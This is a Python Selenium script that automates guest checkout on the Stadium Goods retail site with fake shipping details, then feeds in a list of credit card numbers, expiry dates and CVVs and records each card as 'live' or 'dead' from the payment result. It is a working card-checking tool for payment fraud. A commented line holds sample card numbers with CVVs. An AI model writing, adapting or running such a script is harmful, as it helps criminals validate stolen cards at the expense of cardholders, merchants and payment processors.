import selenium
import random
import string
import time
from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver import ActionChains
from selenium.webdriver.support.select import Select
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
from random import seed
from faker import Faker
from random import randint
from time import sleep
from captche import estadocc
from captche import updatecc
import sys, json, time

global data
num=0
cont=0

fake = Faker(['en-US', 'en_US', 'en_US', 'en-US'])
first_name=fake.first_name()
last_name=fake.last_name()
city=fake.city()
street_address=fake.street_address()
state=fake.state()
zipcode=fake.zipcode()
phone_number=fake.phone_number()
correo=fake.email()

def iselementpresent_css(driver,by):
    try:
        sleep(1)
        driver.find_element_by_css_selector(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_id(driver,by):
    try:
        sleep(1)
        driver.find_element_by_id(by)
        return True
    except NoSuchElementException:
        return False

def elementdisplayed(driver,elemet):
    if driver.find_element_by_xpath(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_id(driver,elemet):
    if driver.find_element_by_id(elemet).is_displayed():
        return True
    else:
        return False
def elementdisplayed_css(driver,elemet):
    if driver.find_element_by_css_selector(elemet).is_displayed():
        return True
    else:
        return False

def click_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).click()
def click_id(driver,elemet):
    driver.find_element_by_id(elemet).click()

def submit_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).submit()

def send_keys_xpath(driver,elemt,keys):
    driver.find_element_by_xpath(elemt).send_keys(keys)

def send_keys_ccs(driver,elemt,keys):
    driver.find_element_by_css_selector(elemt).send_keys(keys)

def send_keys_id(driver,elemt,keys):
    driver.find_element_by_id(elemt).send_keys(keys)

def get_random_string(length):
    letters = string.ascii_lowercase
    result_str = ''.join(random.choice(letters) for i in range(length))
    return result_str

def randomnumber(inicio,fin):
    
    for _ in range(fin):
        value = randint(inicio, fin)
        return value

def iselementpresent(driver,by):
    try:
        sleep(1)
        driver.find_element_by_xpath(by)
        return True
    except NoSuchElementException:
        return False


def tiempoelemento(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_css(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_css(driver,by):
                if driver.find_element_by_css_selector(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_id(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_id(driver,by):
                if driver.find_element_by_id(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def restart(driver):
     global cont
     cont=1
     driver.close()
     driver.quit()
     sleep(1)
     load()

def sum():
    global num
    global cont
    num+=1
    cont+=1

    

def load():
    #print("inicio")

    contcc=0
    while contcc==0:
        resp=estadocc(data[num])
        if(resp==False):
            sumNum()
        else:
            contcc=1

    if num>=len(data):
        sys.exit(1)

    options = webdriver.ChromeOptions()
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--blink-settings=imagesEnabled=false")
    options.add_argument("--incognito")
    options.add_argument("--disable-gpu")
    #options.add_argument("--headless")
    options.add_argument("--disable-infobars")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    #options.set_headless()
    driver = webdriver.Chrome(options=options)
    driver.get("https://www.stadiumgoods.com/stadium-goods-apparel/accessories")
    sleep(1)
   
    clave=get_random_string(10)

    try:
        ##eliminar banner
        if iselementpresent(driver,"/html/body/div[10]/div[2]/div"):
            click_xpath(driver,"/html/body/div[10]/div[2]/div")
            sleep(3)

        if(tiempoelemento(driver,"/html[1]/body[1]/div[2]/div[1]/div[2]/div[1]/div[2]/div[2]/main[1]/div[2]/div[1]/div[2]/div[2]/div[1]/select[1]")):
            select = Select(driver.find_element_by_xpath("/html[1]/body[1]/div[2]/div[1]/div[2]/div[1]/div[2]/div[2]/main[1]/div[2]/div[1]/div[2]/div[2]/div[1]/select[1]"))
            select.select_by_value("PRICE_ASC")
            sleep(0.5)
        else:
            restart(driver)

        producto=str(randomnumber(1, 3))

        if(iselementpresent(driver,"/html[1]/body[1]/div[2]/div[1]/div[2]/div[1]/div[2]/div[2]/main[1]/div[3]/div[3]/div[1]/div[" + producto + "]")):
            sleep(4)
            click_xpath(driver,"/html[1]/body[1]/div[2]/div[1]/div[2]/div[1]/div[2]/div[2]/main[1]/div[3]/div[3]/div[1]/div[" + producto + "]")

        else:
            restart(driver)

        if(tiempoelemento_css(driver,"#product_addtocart_form > section > div.product-essential > div.product-shop > div.product-options-bottom > div.add-to-cart > div.add-to-cart-buttons > button")):
            click_xpath(driver,"/html/body/div[2]/div[1]/div[2]/div/div/div/form/section/div[1]/div[4]/div[2]/div[2]/div[2]/button")
            sleep(2)
            driver.get("https://www.stadiumgoods.com/checkout/onepage/")
            sleep(1)
        else:
            restart(driver)

        if(iselementpresent(driver,"//*[@id='checkout-step-login']/div/div[1]/button")):
            click_xpath(driver,"//*[@id='checkout-step-login']/div/div[1]/button")
            sleep(1)
        else:
            restart(driver)

        if (tiempoelemento_id(driver,"shipping:email")):
            send_keys_id(driver,"shipping:email",correo)
            sleep(1)
            phone="8005621465"
            for a in range(0,10):
                send_keys_id(driver,"shipping:telephone",str(phone[a]))
                sleep(0.2)
            
            sleep(2)
            #<div class="validation-advice" id="advice-required-entry-shipping:telephone" style="">This is a required field.</div>

            
            sleep(2)
            send_keys_id(driver,"shipping:firstname","queso")
            sleep(0.8)
            if(iselementpresent_id(driver,"advice-required-entry-shipping:telephone")):
                if(elementdisplayed_id(driver,"advice-required-entry-shipping:telephone")):
                    for a in range(0,10):
                        send_keys_id(driver,"shipping:telephone",str(phone[a]))
                        sleep(0.2)
            send_keys_id(driver,"shipping:lastname","live")
            sleep(0.8)
            send_keys_id(driver,"shipping:street1","street "+str(randomnumber(1,4)))
            sleep(0.8)
            send_keys_id(driver,"shipping:postcode","33206")
            sleep(0.8)
            send_keys_id(driver,"shipping:city","miami")
            sleep(0.8)
            select = Select(driver.find_element_by_id("shipping:region_id"))
            select.select_by_value("18")
            sleep(1)
            if(tiempoelemento_id(driver,"sg-address-verification-button")):
                sleep(2)
                click_id(driver,"sg-address-verification-button")
                sleep(4)
                driver.execute_script("document.querySelector('#checkout-button-disabled').click();")
                if(tiempoelemento(driver,"/html/body/div[2]/div[1]/div[2]/div[2]/div[2]/ol/li[3]/div[3]/div[1]/form/div/dl/div")):
                    pagar(driver)
                else:
                    restart(driver)
            else:
                restart(driver)
        else:
            restart(driver)
        

        

    except Exception as ex:
        #print(str(ex))
        restart(driver)


def sumNum():
    global num
    num+=1

def pagar(driver):
    try:
       #print("pagaaaar")
       contcc=0
       while contcc==0:
           resp=estadocc(data[num])
           if(resp==False):
               sumNum()
           else:
               contcc=1
       if(num>=len(data)):
           sys.exit(1)
       if num<len(data):
           if cont<15:
               datos = data[num].split('|');
               cc=datos[0]
               mes=datos[1]
               anio=datos[2]
               ccv=datos[3]
               
               if(tiempoelemento_id(driver,"vantiv_cc_cc_number")):
                   sleep(3)
                   send_keys_id(driver,"vantiv_cc_cc_number",cc)
                   sleep(1)
                   send_keys_id(driver,"credit_card_expirations_vantiv",mes+anio[2:4])
                   sleep(3)
                   if len(ccv)==3:
                       send_keys_xpath(driver,"//*[@id='vantiv_cc_cc_type_cvv_div']/div/input",'000')
                   if len(ccv)==4:
                       send_keys_xpath(driver,"//*[@id='vantiv_cc_cc_type_cvv_div']/div/input",'0000')
                   sleep(2)

                   click_id(driver,"place-order")


            
               else:
                    restart(driver)

               sleep(2)

               if confirmar(driver):
                   updatecc(data[num],"live")
                   print("live "+str(data[num]))
                   sum()
                   restart(driver);
               else:
                   updatecc(data[num],"dead")
                   print("dead "+str(data[num]))
                   sum()
                   pagar(driver)
                   
           else:
               restart(driver)
       else:
           sys.exit(1)

    except Exception as ex:
        print(str(ex))
        restart(driver)


def confirmar(driver):
    estado = "";
    resp = False;
    tiempo = 0;

    while estado=="":
        if tiempo<30:
            if iselementpresent(driver,"/html/body/div[2]/div[1]/div[2]/div[2]/div[2]/div[2]/div/div/div[1]"):
                if elementdisplayed(driver,"/html/body/div[2]/div[1]/div[2]/div[2]/div[2]/div[2]/div/div/div[1]"):
                    if driver.find_element_by_xpath("/html/body/div[2]/div[1]/div[2]/div[2]/div[2]/div[2]/div/div/div[1]").text != "" :
                        estado = "dead"
            if iselementpresent(driver,"/html[1]/body[1]/div[2]/div[1]/div[2]/div[1]/div[1]/div[1]/h1[1]"):
                if elementdisplayed(driver,"/html[1]/body[1]/div[2]/div[1]/div[2]/div[1]/div[1]/div[1]/h1[1]"):
                    if driver.find_element_by_xpath("/html[1]/body[1]/div[2]/div[1]/div[2]/div[1]/div[1]/div[1]/h1[1]").text != "" :
                        estado = "live"    
        else:
            estado = "error";
        tiempo=tiempo+1

    if estado=="dead":
        sleep(1)
        if(tiempoelemento(driver,"/html/body/div[2]/div[1]/div[2]/div[2]/div[2]/div[2]/div/div/div[2]/button")):
            click_xpath(driver,"/html/body/div[2]/div[1]/div[2]/div[2]/div[2]/div[2]/div/div/div[2]/button")
            sleep(1)
            driver.find_element_by_id("vantiv_cc_cc_number").clear()
            driver.find_element_by_id("credit_card_expirations_vantiv").clear()
            driver.find_element_by_xpath("//*[@id='vantiv_cc_cc_type_cvv_div']/div/input").clear()
            sleep(2)
            return False
            
        else:
            restart(driver)
            return False
       

    if estado=="live":
        return True

    if estado=="error":
        restart(driver)
        return False



try:
    data = (sys.argv[1])
    #data="[ 4168328963301630|01|2024|283 , 5523140001001057|01|2024|644 , 5111380100767442|06|2022|502 ]"
   
except:
    print ('ERROR')
    sys.exit(1)
data= (data.replace("[",""))
data= (data.replace("]",""))
data= (data.replace(" ",""))

data=data.split(",")
# for a in range(0,len(data)):
#     print(data[a])

load()









